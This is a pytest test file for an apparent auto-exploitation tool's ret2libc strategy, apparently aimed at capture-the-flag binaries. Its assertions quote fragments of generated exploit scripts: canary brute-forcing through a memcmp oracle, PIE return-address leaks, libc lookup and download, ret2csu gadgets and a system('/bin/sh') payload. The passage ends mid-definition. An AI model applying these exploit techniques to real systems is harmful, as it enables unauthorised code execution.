"""bunder/popchain ret2libc chains: canary leak protocols, derive windows, bundled libc."""

from __future__ import annotations

from triage_web.autopwn.classify import classify
from triage_web.autopwn.runner import ProcResult


def test_ret2libc_declines_when_a_win_target_already_exists(autopwn_samples):
    from triage_web.autopwn.strat_ret2libc import solve_ret2libc

    r = solve_ret2libc(str(autopwn_samples["ret2win"]))
    assert not r.ok and "(win), which ret2win covers" in r.reason


def test_ret2libc_declines_without_a_leak_capable_import(monkeypatch, autopwn_samples):
    from triage_web.autopwn import strat_ret2libc

    monkeypatch.setattr(strat_ret2libc, "_pick_win", lambda ldr, disasm, want: (None, None))
    monkeypatch.setattr(strat_ret2libc.BinaryLoader, "get_imports", lambda self: [{"name": "read"}, {"name": "exit"}])
    r = strat_ret2libc.solve_ret2libc(str(autopwn_samples["ret2libc"]))
    assert not r.ok and "no puts/printf/write import" in r.reason


def test_ret2libc_finds_offset_and_leak_fn_without_running(monkeypatch, autopwn_samples):
    from triage_web.autopwn import strat_ret2libc

    captured: dict = {}

    def fake_run_script(script, **kwargs):
        captured["script"] = script
        captured.update(kwargs)
        return ProcResult(0, b"", b"", False, 0.0, "")

    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    r = strat_ret2libc.solve_ret2libc(str(autopwn_samples["ret2libc"]))
    assert r.leak_fn == "puts"
    assert r.offset == 40
    assert captured["net"] == "full"
    assert "LEAK_FN = 'puts'" in captured["script"]
    assert "OFFSET = 40" in captured["script"]


def test_ret2libc_forwards_server_cmd_and_port(monkeypatch, autopwn_samples):
    from triage_web.autopwn import strat_ret2libc

    captured: dict = {}

    def fake_run_script(script, **kwargs):
        captured.update(kwargs)
        return ProcResult(0, b"", b"", False, 0.0, "")

    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    strat_ret2libc.solve_ret2libc(
        str(autopwn_samples["ret2libc"]), host="1.2.3.4", port=1337, server_cmd="FLAG=x socat ..."
    )
    assert captured["server_cmd"] == "FLAG=x socat ..."
    assert captured["server_port"] == 1337
    assert captured["net"] == "full"


def test_ret2libc_script_fails_cleanly_without_a_register_gadget():
    from triage_web.autopwn.strat_ret2libc import _emit_script

    script = _emit_script("/bin/true", 40, "puts", "127.0.0.1", None)
    # One die() helper prints the marker; all three no-go exits (csu-on-PIE,
    # no register control at all, strike without gadgets) route through it -
    # the runtime diagnosis is deliberate, not a crash.
    assert script.count("GADGET_ERROR") == 1
    assert script.count("die(") == 4  # the def plus three no-go call sites
    assert "except Exception" in script


def test_ret2libc_script_carries_the_ret2csu_fallback_chain():
    from triage_web.autopwn.strat_ret2libc import _emit_script

    script = _emit_script("/bin/true", 40, "puts", "127.0.0.1", None)
    # Byte-pattern csu search (fixed gcc codegen, immune to gadget-dump
    # dedup quirks), executable-segment filtered, PIE-refused with a reason.
    assert 'CSU_POP = b"\\x5b\\x5d\\x41\\x5c\\x41\\x5d\\x41\\x5e\\x41\\x5f\\xc3"' in script
    assert "find_in_exec" in script
    assert "pop_addr is None or call_addr is None or elf.pie" in script
    assert "cannot express the 64-bit leak argument" in script
    assert "ret2csu" in script


def test_ret2libc_script_resolves_pie_base_and_downloads_libc_for_the_strike():
    from triage_web.autopwn.strat_ret2libc import _emit_script

    script = _emit_script("/bin/true", 40, "puts", "127.0.0.1", None)
    assert "io.libs()" in script
    assert "PIEBASE:" in script
    assert "PIE_REMOTE" in script
    # Strike built from the identified libc's own gadgets, with the binary's
    # gadgets kept as the download-failure fallback.
    assert 'urlopen(info["downloadUrl"]' in script
    assert "gzip.decompress" in script
    assert 'find_gadget(["pop rdi", "ret"])' in script
    assert "STRIKE:" in script
    assert "binary-gadget" in script


def test_ret2libc_surfaces_technique_strike_and_pie_markers_in_the_log(monkeypatch, autopwn_samples):
    from triage_web.autopwn import strat_ret2libc

    out = (
        b"TECHNIQUE: csu\nSTRIKE: libc-gadget\nPIEBASE: 0x555554000\n"
        b"LEAK: 0x7ffff7c00000\nLIBC: libc6_2.31-0ubuntu9.2_amd64 base: 0x7ffff7c00000\n"
    )

    def fake_run_script(script, **kwargs):
        return ProcResult(0, out, b"", False, 1.0, "fake", runnable=True)

    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    r = strat_ret2libc.solve_ret2libc(str(autopwn_samples["ret2libc"]))
    assert "leak chain technique: csu" in r.log
    assert "strike chain: libc-gadget" in r.log
    assert "PIE load base: 0x555554000" in r.log
    assert not r.ok


def test_ret2libc_remote_pie_and_gadget_diagnoses_replace_the_generic_reason(monkeypatch, autopwn_samples):
    from triage_web.autopwn import strat_ret2libc

    def fake_run_script(script, **kwargs):
        return ProcResult(1, b"PIE_REMOTE: target is PIE and no local process exists\n", b"", False, 1.0, "fake")

    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    r = strat_ret2libc.solve_ret2libc(str(autopwn_samples["ret2libc"]), host="1.2.3.4", port=1337)
    assert r.reason == "target is PIE and no local process exists"

    def fake_run_script_gadget(script, **kwargs):
        return ProcResult(
            1,
            b"GADGET_ERROR: no register-setting gadget and no ret2csu gadget pair in the binary\n",
            b"",
            False,
            1.0,
            "fake",
        )

    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script_gadget)
    r = strat_ret2libc.solve_ret2libc(str(autopwn_samples["ret2libc"]))
    assert r.reason == "no register-setting gadget and no ret2csu gadget pair in the binary"


# --- the memcmp-oracle canary path -----------------------------------


def test_detect_canary_oracle_gate_activates_and_declines(autopwn_samples):
    from triage_web.autopwn.strat_ret2libc import _detect_canary_oracle
    from triage_web.loader import BinaryLoader

    # guessing-game-shaped import set: compare pair + canary handler + read sink
    assert (
        _detect_canary_oracle(
            {"memcmp", "puts", "read", "strlen", "getchar", "open", "close", "exit", "setvbuf", "__stack_chk_fail"}
        )
        is True
    )
    # the samples' ret2libc fixture set (real imports off disk) must not activate it
    ldr = BinaryLoader(str(autopwn_samples["ret2libc"]))
    imports = {i["name"].split("@")[0] for i in ldr.get_imports()}
    ldr.close()
    assert _detect_canary_oracle(imports) is False
    # each gate leg declines on its own
    assert _detect_canary_oracle({"memcmp", "strlen", "read"}) is False  # no __stack_chk_fail
    assert _detect_canary_oracle({"memcmp", "__stack_chk_fail", "read"}) is False  # strlen missing
    assert _detect_canary_oracle({"memcmp", "strlen", "__stack_chk_fail", "puts"}) is False  # no read-family sink


def test_oracle_protocol_selector_derives_markers_from_binary_strings():
    from triage_web.autopwn.strat_ret2libc import _oracle_protocol

    # shaped like the real binary's get_strings() output, farewell included
    strings = [
        "close",
        "[-] open /dev/urandom",
        "[-] read /dev/urandom",
        "[-] close /dev/urandom",
        "Guess the secret!",
        "You win!",
        "You lose!",
        "Wanna play again? (y/n)",
        "Goodbye!",
        "challenge.c",
    ]
    assert _oracle_protocol(strings) == {
        "prompt": "Guess the secret!",
        "win": "You win!",
        "lose": "You lose!",
        "cont": "Wanna play again? (y/n)",
    }


def test_oracle_protocol_selector_is_fail_closed_on_non_unique_markers():
    from triage_web.autopwn.strat_ret2libc import _oracle_protocol

    base = ["You win!", "You lose!", "Wanna play again? (y/n)", "Only one!"]
    assert _oracle_protocol(base) == {
        "prompt": "Only one!",
        "win": "You win!",
        "lose": "You lose!",
        "cont": "Wanna play again? (y/n)",
    }
    # two '!'-terminated short strings before the win/lose pair: loop adjacency ambiguous
    assert (
        _oracle_protocol(["First!", "Second!", "You win!", "You lose!", "Wanna play again? (y/n)", "Farewell!"]) is None
    )
    # every marker must be unique
    assert _oracle_protocol(["You win!", "You win!", "You lose!", "Wanna play again? (y/n)", "Only one!"]) is None
    assert _oracle_protocol(["You win!", "You lose!", "You lose!", "Wanna play again? (y/n)", "Only one!"]) is None
    assert _oracle_protocol(["You win!", "You lose!", "More? (y/n)", "Again? (y/n)", "Only one!"]) is None
    assert _oracle_protocol(["You win!", "You lose!", "Wanna play again? (y/n)"]) is None  # no prompt at all


def test_build_oracle_probe_byte_layouts_match_the_checker():
    from triage_web.autopwn.strat_ret2libc import _build_oracle_probe

    # canary config: 16 zero-free padding bytes, prefix b"A", block grows to 7
    pad = b"P" * 16
    block = bytes(range(1, 8))
    for k in range(7):
        p = _build_oracle_probe(pad, b"A", block[:k], 0x7F, 0x28)
        assert len(p) == 0x28 + 16 + 1 + k  # input_size + padding + prefix + block
        assert p[:16] == pad and p[0x28:0x38] == pad  # same anchor bytes in both compare regions
        assert p[0x38 : 0x38 + 1 + k] == b"A" + block[:k]  # anchor continues at the canary slot
        cand_pos = 16 + 1 + k
        assert p[cand_pos] == 0x7F  # the candidate byte at the first unanchored position
        partner = 0x28 + 16 + 1 + k
        assert partner == len(p)  # its compare partner is one past the payload's end:
        # the compared byte is the untouched original (the canary byte under test)
    # byte-for-byte, one round hand-computed (k=2)
    p = _build_oracle_probe(pad, b"A", block[:2], 0x7F, 0x28)
    assert p == pad + b"A\x01\x02\x7f\x00AAA" + b"A" * 16 + pad + b"A\x01\x02"

    # PIE config: 32 zero-free padding bytes, empty prefix, 6-byte block
    pad2 = b"Q" * 32
    blk = bytes(range(1, 7))
    for k in range(6):
        p = _build_oracle_probe(pad2, b"", blk[:k], 0x80, 0x28)
        assert len(p) == 0x28 + 32 + k
        assert p[:32] == pad2 and p[0x28:0x48] == pad2  # anchor covers the secret AND the canary
        assert p[0x48 : 0x48 + k] == blk[:k]  # anchor continues at the ret slot
        assert p[32 + k] == 0x80
        assert 0x28 + 32 + k == len(p)  # partner one past the end: the untouched ret byte
    p = _build_oracle_probe(pad2, b"", blk[:3], 0x80, 0x28)
    assert p == pad2 + blk[:3] + b"\x80\x00AAA" + pad2 + blk[:3]


_CANARY_PROTOCOL = {
    "prompt": "Guess the secret!",
    "win": "You win!",
    "lose": "You lose!",
    "cont": "Wanna play again? (y/n)",
}


def test_ret2libc_nocanary_script_stays_byte_identical():
    import hashlib

    from triage_web.autopwn.strat_ret2libc import _emit_script

    script = _emit_script("/bin/true", 40, "puts", "127.0.0.1", None)
    # the pre-change no-canary output pinned whole: the canary machinery must not
    # drift a single byte of the flow every other pwn row takes (re-pinned when the
    # serve-bases env forwarding landed in the emitted script)
    assert (
        hashlib.sha256(script.encode("utf-8")).hexdigest()
        == "0488b505f37cf0071093996ff5dcf5ef214a55fa2955762a42ecf44932cf0f84"
    )
    # the interpolation points the canary path rewires, pinned exactly
    assert 'seq.append(elf.symbols["main"])' in script
    assert 'chain.append(elf.symbols["main"])' in script
    assert 'payload1 = flat({OFFSET: b"".join(p64(v) for v in seq)})' in script
    assert "payload2 = flat({OFFSET: align + p64(pop_rdi_l) + p64(binsh) + p64(system_addr)})" in script
    assert "io.send(payload2)" in script
    assert "CANARY" not in script and "play(" not in script


def test_ret2libc_canary_script_carries_stage0_protocol_and_layout():
    from triage_web.autopwn.strat_ret2libc import _emit_script

    script = _emit_script(
        "/bin/true",
        0x48,
        "puts",
        "127.0.0.1",
        None,
        "read",
        canary=True,
        protocol=_CANARY_PROTOCOL,
        reentry="game",
    )
    # stage 0: the checker-faithful brute with reconnect retries and markers
    assert "for attempt in range(1, 11):" in script  # MAX_ATTEMPTS = 10
    assert "INPUT_SIZE = 40" in script  # ret_off - 0x20
    assert 'guess = prefix + block + bytes([cand]) + b"\\x00"' in script
    assert 'guess += b"A" * ((-len(guess)) % 8)' in script
    assert 'brute(io, b"A" * ((OFFSET - 0x10) - INPUT_SIZE), b"A", 7)' in script
    assert 'print("ATTEMPT:", attempt)' in script
    assert 'print("CANARY:", hex(CANARY))' in script
    # protocol-aware interaction: the y/n continuation is answered between
    # every pair of interactions (the game blocks on getchar() otherwise)
    assert "PROMPT = ('Guess the secret!').encode() + b\"\\n\"" in script
    assert "WIN_M = ('You win!').encode()" in script
    assert "LOSE_M = ('You lose!').encode()" in script
    assert "CONT = ('Wanna play again? (y/n)').encode() + b\"\\n\"" in script
    assert 'io.sendafter(CONT, b"y" if nxt else b"n", timeout=10)' in script
    assert "play(payload1, io, False)" in script
    assert "play(payload2, io, False)" in script
    # the brute answers the continuation after EVERY probe (win or lose) - the
    # game blocks on getchar() otherwise and the next probe would be swallowed
    # as the continuation answer (live-verified failure mode)
    assert 'io.sendafter(CONT, b"y", timeout=10)' in script
    # the brute's own continuation send sits inside brute(), before its return
    assert script.index('io.sendafter(CONT, b"y", timeout=10)') < script.index("for attempt in range(1, 11):")
    # canary + rbp placeholder restored in every payload; re-entry is the
    # derived overflow function, not main; the strike keeps the slots1 parity
    assert 'payload1 = flat({OFFSET - 0x10: CANARY, OFFSET - 0x8: 0, OFFSET: b"".join(p64(v) for v in seq)})' in script
    assert "slots1 % 2 == 0" in script
    assert "seq.append(elf.symbols['game'])" in script
    assert 'elf.symbols["main"]' not in script
    # one die() helper + the three no-go exits + the stage-0 exhaustion exit +
    # the play desync guard + the leak harvest + the two EOF guards
    assert script.count("die(") == 9


def test_ret2libc_canary_served_script_brutes_the_return_address_and_prints_pie_leak():
    from triage_web.autopwn.strat_ret2libc import _emit_script

    script = _emit_script(
        "/bin/true",
        0x48,
        "puts",
        "127.0.0.1",
        1337,
        "read",
        canary=True,
        protocol=_CANARY_PROTOCOL,
        reentry="game",
    )
    assert 'brute(io, b"A" * (OFFSET - INPUT_SIZE), b"", 6)' in script  # ret bytes 0-5
    assert 'print("PIE_LEAK:", hex(PIE_LEAK))' in script
    assert "for attempt in range(1, 11):" in script
    # the task-1 intermediate: the remote-PIE refusal survives until the
    # bundled-identification consumer replaces it (task 2)
    assert "PIE_REMOTE" in script


def test_ret2libc_canary_chain_is_single_leak_within_the_read_budget():
    from triage_web.autopwn.strat_ret2libc import _emit_script

    # read(0, input, 0x68) caps the leak-stage write at OFFSET + 0x20 bytes: the
    # two-leak shape (7 slots) is truncated past its fourth slot and crashes
    # after the first leak (live-verified); the canary chain is single-leak
    # (4 slots = 32 bytes == the cap); the no-canary shape keeps both leaks
    # (pinned byte-identical by the hash test above).
    served = _emit_script(
        "/bin/true",
        0x48,
        "puts",
        "127.0.0.1",
        1337,
        "read",
        canary=True,
        protocol=_CANARY_PROTOCOL,
        reentry="game",
    )
    local = _emit_script(
        "/bin/true",
        0x48,
        "puts",
        "127.0.0.1",
        None,
        "read",
        canary=True,
        protocol=_CANARY_PROTOCOL,
        reentry="game",
    )
    nocanary = _emit_script("/bin/true", 40, "puts", "127.0.0.1", None)
    for script in (served, local):
        assert "elf.got[SECOND_FN]" not in script  # no second-leak chain slots
        assert "csu_unit(SECOND_FN)" not in script
        assert "seq.append(elf.symbols['game'])" in script
    assert "elf.got[SECOND_FN]" in nocanary
    assert "csu_unit(SECOND_FN)" in nocanary


def test_ret2libc_bundled_match_survives_the_identification_reset():
    from triage_web.autopwn.strat_ret2libc import _emit_script

    # the identification variables must initialize BEFORE the bundled block:
    # the local-loop reset used to sit after it and clobber a successful
    # bundled match (it empties LIBS, so the script fell through to a
    # single-symbol libc.rip query and died "ambiguous"; live-verified). The
    # no-companions shape keeps the reset where the local loop needs it,
    # byte-identical (hash pin above).
    bundled = _emit_script(
        "/bin/true",
        0x48,
        "puts",
        "127.0.0.1",
        1337,
        "read",
        canary=True,
        protocol=_CANARY_PROTOCOL,
        reentry="game",
        bundled={
            "libc": "/srv/bundle/libc.so.6",
            "ld": "/srv/bundle/ld.so",
            "libdirs": "/srv/bundle",
            "identity": "libc.so.6 (build-id eebe5d5f4b60)",
        },
        ret_site=0x1483,
    )
    nocanary = _emit_script("/bin/true", 40, "puts", "127.0.0.1", None)
    assert bundled.count("libc = libc_base = libc_id = None") == 1
    assert bundled.index("libc = libc_base = libc_id = None") < bundled.index("if BUNDLED_LIBC:")
    assert bundled.index("for p, b in LIBS.items():") > bundled.index("if BUNDLED_LIBC:")
    assert nocanary.count("libc = libc_base = libc_id = None") == 1
    assert nocanary.index("libc = libc_base = libc_id = None") < nocanary.index("for p, b in LIBS.items():")


class _FakeLdr:
    def __init__(self, imports, funcs, code):
        self._imports, self._funcs, self._code = imports, funcs, code

    def get_imports(self):
        return self._imports

    def get_functions(self):
        return self._funcs

    def read_vaddr(self, vaddr, size):
        return self._code.get(vaddr, b"")[:size]


def test_derive_overflow_function_finds_the_sink_caller():
    from triage_web.autopwn.strat_ret2libc import _derive_overflow_function
    from triage_web.engine import Disassembler

    # game@0x1000 calls read@plt(0x1120); main@0x1200 calls game - the sink
    # caller (and the re-entry symbol) is derived from the disasm, not a name
    code = {
        0x1000: b"\x55\xe8\x1a\x01\x00\x00\x5d\xc3",  # call rel32 -> 0x1120
        0x1200: b"\x55\xe8\xfa\xfd\xff\xff\x5d\xc3",  # call rel32 -> 0x1000
    }
    ldr = _FakeLdr(
        [{"name": "read", "address": 0x1120}, {"name": "memcmp", "address": 0x1130}],
        [("game", 0x1000), ("main", 0x1200)],
        code,
    )
    assert _derive_overflow_function(ldr, Disassembler(), {"read"}) == "game"


def test_derive_overflow_function_falls_back_to_the_heuristic_on_ambiguity(monkeypatch):
    from triage_web.autopwn import strat_ret2libc
    from triage_web.engine import Disassembler

    # two functions call the sink: undecidable -> the analysis heuristic's
    # overflow-site function (the site whose unsafe calls include the sink)
    code = {
        0x900: b"\x55\xe8\x1a\x08\x00\x00\xc3",  # call rel32 -> 0x1120
        0x1000: b"\x55\xe8\x1a\x01\x00\x00\xc3",  # call rel32 -> 0x1120
        0x1200: b"\xc3",
    }
    ldr = _FakeLdr(
        [{"name": "read", "address": 0x1120}],
        [("one", 0x900), ("two", 0x1000), ("main", 0x1200)],
        code,
    )
    monkeypatch.setattr(
        strat_ret2libc,
        "overflow_sites",
        lambda *a, **k: [{"function": "heuristic_site", "unsafe_calls": ["read"]}],
    )
    assert strat_ret2libc._derive_overflow_function(ldr, Disassembler(), {"read"}) == "heuristic_site"
    monkeypatch.setattr(strat_ret2libc, "overflow_sites", lambda *a, **k: [])
    assert strat_ret2libc._derive_overflow_function(ldr, Disassembler(), {"read"}) is None


def test_derive_overflow_function_uses_the_heuristic_without_capstone(monkeypatch):
    from triage_web.autopwn import strat_ret2libc

    ldr = _FakeLdr([{"name": "read", "address": 0x1120}], [("game", 0x1000)], {0x1000: b"\xc3"})
    monkeypatch.setattr(
        strat_ret2libc,
        "overflow_sites",
        lambda *a, **k: [{"function": "heuristic_site", "unsafe_calls": ["read"]}],
    )
    assert strat_ret2libc._derive_overflow_function(ldr, None, {"read"}) == "heuristic_site"


def test_ret2libc_canary_gate_activates_the_oracle_path(monkeypatch, autopwn_samples):
    from triage_web.autopwn import strat_ret2libc

    imports = [
        {"name": n}
        for n in ("memcmp", "puts", "read", "strlen", "getchar", "open", "close", "exit", "setvbuf", "__stack_chk_fail")
    ]
    captured: dict = {}

    def fake_run_script(script, **kwargs):
        captured["script"] = script
        return ProcResult(0, b"", b"", False, 0.0, "")

    monkeypatch.setattr(strat_ret2libc.BinaryLoader, "get_imports", lambda self: imports)
    monkeypatch.setattr(
        strat_ret2libc.BinaryLoader,
        "get_strings",
        lambda self, min_len=4: ["Guess the secret!", "You win!", "You lose!", "Wanna play again? (y/n)"],
    )
    monkeypatch.setattr(strat_ret2libc, "_pick_win", lambda ldr, disasm, want: (None, None))
    monkeypatch.setattr(strat_ret2libc, "_find_offset", lambda path, ldr, disasm, log: 0x48)
    monkeypatch.setattr(strat_ret2libc, "_derive_overflow_function", lambda ldr, disasm, sinks: "game")
    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    r = strat_ret2libc.solve_ret2libc(str(autopwn_samples["ret2libc"]))
    assert "canary oracle path active: re-entering game; stage 0 leaks the canary" in r.log
    assert "for attempt in range(1, 11):" in captured["script"]
    assert "elf.symbols['game']" in captured["script"]
    assert "PROMPT" in captured["script"]


def test_ret2libc_canary_gate_declines_when_the_protocol_is_not_derivable(monkeypatch, autopwn_samples):
    from triage_web.autopwn import strat_ret2libc

    imports = [
        {"name": n}
        for n in ("memcmp", "puts", "read", "strlen", "getchar", "open", "close", "exit", "setvbuf", "__stack_chk_fail")
    ]
    captured: dict = {}

    def fake_run_script(script, **kwargs):
        captured["script"] = script
        return ProcResult(0, b"", b"", False, 0.0, "")

    monkeypatch.setattr(strat_ret2libc.BinaryLoader, "get_imports", lambda self: imports)
    monkeypatch.setattr(strat_ret2libc.BinaryLoader, "get_strings", lambda self, min_len=4: ["hello world"])
    monkeypatch.setattr(strat_ret2libc, "_pick_win", lambda ldr, disasm, want: (None, None))
    monkeypatch.setattr(strat_ret2libc, "_find_offset", lambda path, ldr, disasm, log: 0x48)
    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    r = strat_ret2libc.solve_ret2libc(str(autopwn_samples["ret2libc"]))
    assert any("prompt protocol is not derivable" in line for line in r.log)
    assert "CANARY" not in captured["script"]  # the no-canary flow ran unchanged


def test_ret2libc_canary_gate_declines_when_reentry_is_undecidable(monkeypatch, autopwn_samples):
    from triage_web.autopwn import strat_ret2libc

    imports = [
        {"name": n}
        for n in ("memcmp", "puts", "read", "strlen", "getchar", "open", "close", "exit", "setvbuf", "__stack_chk_fail")
    ]
    captured: dict = {}

    def fake_run_script(script, **kwargs):
        captured["script"] = script
        return ProcResult(0, b"", b"", False, 0.0, "")

    monkeypatch.setattr(strat_ret2libc.BinaryLoader, "get_imports", lambda self: imports)
    monkeypatch.setattr(
        strat_ret2libc.BinaryLoader,
        "get_strings",
        lambda self, min_len=4: ["Guess the secret!", "You win!", "You lose!", "Wanna play again? (y/n)"],
    )
    monkeypatch.setattr(strat_ret2libc, "_pick_win", lambda ldr, disasm, want: (None, None))
    monkeypatch.setattr(strat_ret2libc, "_find_offset", lambda path, ldr, disasm, log: 0x48)
    monkeypatch.setattr(strat_ret2libc, "_derive_overflow_function", lambda ldr, disasm, sinks: None)
    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    r = strat_ret2libc.solve_ret2libc(str(autopwn_samples["ret2libc"]))
    assert any("overflow function to re-enter is not derivable" in line for line in r.log)
    assert "CANARY" not in captured["script"]


def test_ret2libc_surfaces_canary_pie_leak_attempt_and_bundled_markers(monkeypatch, autopwn_samples):
    from triage_web.autopwn import strat_ret2libc

    out = (
        b"CANARY: 0x51a3d4e2f9087600\nPIE_LEAK: 0x555555555483\nATTEMPT: 1\nATTEMPT: 2\n"
        b"BUNDLED: libc.so.6 (build-id 490fef840324)\n"
        b"TECHNIQUE: direct\nLEAK: 0x7ffff7c00000\nLIBC: libc.so.6 base: 0x7ffff7c00000\n"
    )

    def fake_run_script(script, **kwargs):
        return ProcResult(0, out, b"", False, 1.0, "fake", runnable=True)

    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    r = strat_ret2libc.solve_ret2libc(str(autopwn_samples["ret2libc"]))
    assert "canary leaked: 0x51a3d4e2f9087600" in r.log
    assert "PIE leak (return address): 0x555555555483" in r.log
    assert "brute retry rounds exhausted: 2" in r.log
    assert "bundled libc: libc.so.6 (build-id 490fef840324)" in r.log
    assert r.bundled_used is True
    assert r.bundled_libc == "libc.so.6 (build-id 490fef840324)"
    assert not r.ok


# --- bundled-loader spawn + companions threading (19-02 task 2) ---------------


def test_ret2libc_forwards_companions_into_the_emitted_script(monkeypatch, autopwn_samples):
    from pathlib import Path

    from triage_web.autopwn import strat_ret2libc

    def run_path(p):
        return str(Path(p).resolve())

    captured: dict = {}

    def fake_run_script(script, **kwargs):
        captured["script"] = script
        return ProcResult(0, b"", b"", False, 0.0, "")

    monkeypatch.setattr(strat_ret2libc, "_pick_win", lambda ldr, disasm, want: (None, None))
    monkeypatch.setattr(strat_ret2libc, "_find_offset", lambda path, ldr, disasm, log: 40)
    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    r = strat_ret2libc.solve_ret2libc(
        str(autopwn_samples["ret2libc"]),
        companions={"libc": "/srv/bundle/libc.so.6", "ld": "/srv/bundle/ld.so"},
    )
    script = captured["script"]
    # the loader-wrapped local spawn with ABSOLUTE components (a relative
    # --library-path silently binds the system libc), plus the script's own
    # absolute-path assertion; every emitted path is resolved absolute
    assert 'process([BUNDLED_LD, "--library-path", BUNDLED_LIBS, exe])' in script
    assert f"BUNDLED_LD = '{run_path('/srv/bundle/ld.so')}'" in script
    assert f"BUNDLED_LIBC = '{run_path('/srv/bundle/libc.so.6')}'" in script
    assert f"BUNDLED_LIBS = '{run_path('/srv/bundle/libc.so.6').rsplit('/', 1)[0]}'" in script
    assert "must be absolute - a relative --library-path silently binds the system libc" in script
    # the companions-carried file is the first identification source
    assert 'print("BUNDLED:", BUNDLED_ID)' in script
    assert "bundled_used" not in script  # the informational fields are host-side only
    assert r.bundled_used is True  # the loader ran even though the fake produced no markers
    assert r.bundled_libc is None


def test_ret2libc_bundled_identification_precedes_libc_rip_and_falls_through(monkeypatch, autopwn_samples):
    from triage_web.autopwn.strat_ret2libc import _emit_script

    script = _emit_script(
        "/bin/true",
        40,
        "puts",
        "127.0.0.1",
        None,
        None,
        bundled={
            "libc": "/srv/bundle/libc.so.6",
            "ld": "/srv/bundle/ld.so",
            "libdirs": "/srv/bundle",
            "identity": "libc.so.6 (build-id 490fef840324)",
        },
    )
    # Order pinned structurally: the bundled identification block sits
    # between the leak harvest and the local-child loop, and libc.rip stays last
    assert script.index('print("BUNDLED:", BUNDLED_ID)') < script.index("for p, b in LIBS.items():")
    assert script.index("for p, b in LIBS.items():") < script.index("https://libc.rip/api/find")
    # the bundled libc is rebased at leak - sym[leak_fn] and the second leak
    # must agree before it is trusted; on mismatch the loop and libc.rip follow
    assert "base = addr - off if off else None" in script
    assert "agrees = base is not None and (" in script
    assert "BUNDLED_MISMATCH: the bundled libc disagrees with the second leak; falling through" in script
    assert "BUNDLED_LOAD_FAIL:" in script
    assert "LIBS = {}" in script  # on a match the local-child loop is skipped
    # the loader argv's die() adds one no-go exit to the bundled script
    assert script.count("die(") == 5  # def + 3 no-go exits + the absolute-path assertion


def test_ret2libc_remote_oracle_replaces_the_pie_refusal_only_for_oracle_rows(monkeypatch, autopwn_samples):
    from triage_web.autopwn.strat_ret2libc import _emit_script

    canary_served = _emit_script(
        "/bin/true",
        0x48,
        "puts",
        "127.0.0.1",
        1337,
        "read",
        canary=True,
        protocol=_CANARY_PROTOCOL,
        reentry="game",
        ret_site=0x1483,
    )
    # the oracle row computes the base from the stage-0 leak and the host-derived
    # call-site offset, failing closed only when an input is missing
    assert "elf.address = PIE_LEAK - RET_SITE" in canary_served
    assert 'print("PIEBASE:", hex(elf.address), "(stage-0 leak minus the call-site offset)")' in canary_served
    assert "PIE_LEAK is None or RET_SITE is None" in canary_served
    assert "no host-derived call-site offset" in canary_served

    plain_served = _emit_script("/bin/true", 40, "puts", "127.0.0.1", 1337)
    # the old refusal text survives verbatim for non-oracle paths
    assert "PIE_REMOTE: target is PIE and no local process exists to read a load base from; " in plain_served
    assert "elf.address = PIE_LEAK - RET_SITE" not in plain_served


def test_ret2libc_remote_oracle_markers_set_the_bundled_fields(monkeypatch, autopwn_samples):
    from triage_web.autopwn import strat_ret2libc

    imports = [
        {"name": n}
        for n in ("memcmp", "puts", "read", "strlen", "getchar", "open", "close", "exit", "setvbuf", "__stack_chk_fail")
    ]
    out = (
        b"CANARY: 0x51a3d4e2f9087600\nPIE_LEAK: 0x555555555483\n"
        b"PIEBASE: 0x555554000 (stage-0 leak minus the call-site offset)\n"
        b"BUNDLED: libc.so.6 (build-id 490fef840324)\n"
        b"LIBC: libc.so.6 (build-id 490fef840324) base: 0x7ffff7c00000\n"
        b"TECHNIQUE: direct\nLEAK: 0x7ffff7c00000\nSTRIKE: libc-gadget\n"
    )

    def fake_run_script(script, **kwargs):
        return ProcResult(0, out, b"", False, 1.0, "fake", runnable=True)

    monkeypatch.setattr(strat_ret2libc.BinaryLoader, "get_imports", lambda self: imports)
    monkeypatch.setattr(
        strat_ret2libc.BinaryLoader,
        "get_strings",
        lambda self, min_len=4: ["Guess the secret!", "You win!", "You lose!", "Wanna play again? (y/n)"],
    )
    monkeypatch.setattr(strat_ret2libc, "_pick_win", lambda ldr, disasm, want: (None, None))
    monkeypatch.setattr(strat_ret2libc, "_find_offset", lambda path, ldr, disasm, log: 0x48)
    monkeypatch.setattr(strat_ret2libc, "_derive_overflow_function", lambda ldr, disasm, sinks: "game")
    monkeypatch.setattr(strat_ret2libc, "run_script", fake_run_script)
    r = strat_ret2libc.solve_ret2libc(
        str(autopwn_samples["ret2libc"]),
        port=1337,
        companions={"libc": "/srv/bundle/libc.so.6", "ld": "/srv/bundle/ld.so"},
    )
    assert r.bundled_used is True
    assert r.bundled_libc == "libc.so.6 (build-id 490fef840324)"
    assert "PIE load base: 0x555554000" in r.log
    assert "canary leaked: 0x51a3d4e2f9087600" in r.log


def test_derive_ret_site_finds_the_single_call_site():
    from triage_web.autopwn.strat_ret2libc import _derive_ret_site
    from triage_web.engine import Disassembler

    # main@0x1200 calls game@0x1000 (call at 0x1201, size 5) - the pushed
    # return address is the next-instruction address 0x1206
    code = {
        0x1000: b"\x55\x5d\xc3",
        0x1200: b"\x55\xe8\xfa\xfd\xff\xff\x5d\xc3",
    }
    ldr = _FakeLdr([], [("game", 0x1000), ("main", 0x1200)], code)
    assert _derive_ret_site(ldr, Disassembler(), "game") == 0x1206

    # two call sites: ambiguous -> fail closed (None)
    code2 = {
        0x1000: b"\x55\x5d\xc3",
        0x1200: b"\xe8\xfa\xfd\xff\xff",
        0x1300: b"\xe8\xfa\xfd\xff\xff",
    }
    ldr2 = _FakeLdr([], [("game", 0x1000), ("main", 0x1200), ("sub_1300", 0x1300)], code2)
    assert _derive_ret_site(ldr2, Disassembler(), "game") is None
    assert _derive_ret_site(ldr2, None, "game") is None  # no capstone -> undecidable


def _PartialDisasm(raise_at):
    # a disassembler stand-in that decodes every region into one call insn with
    # a NON-hex operand (the op_str ValueError branch), except the bases in
    # raise_at, which blow up (the disassemble-exception branch)
    class _Impl:
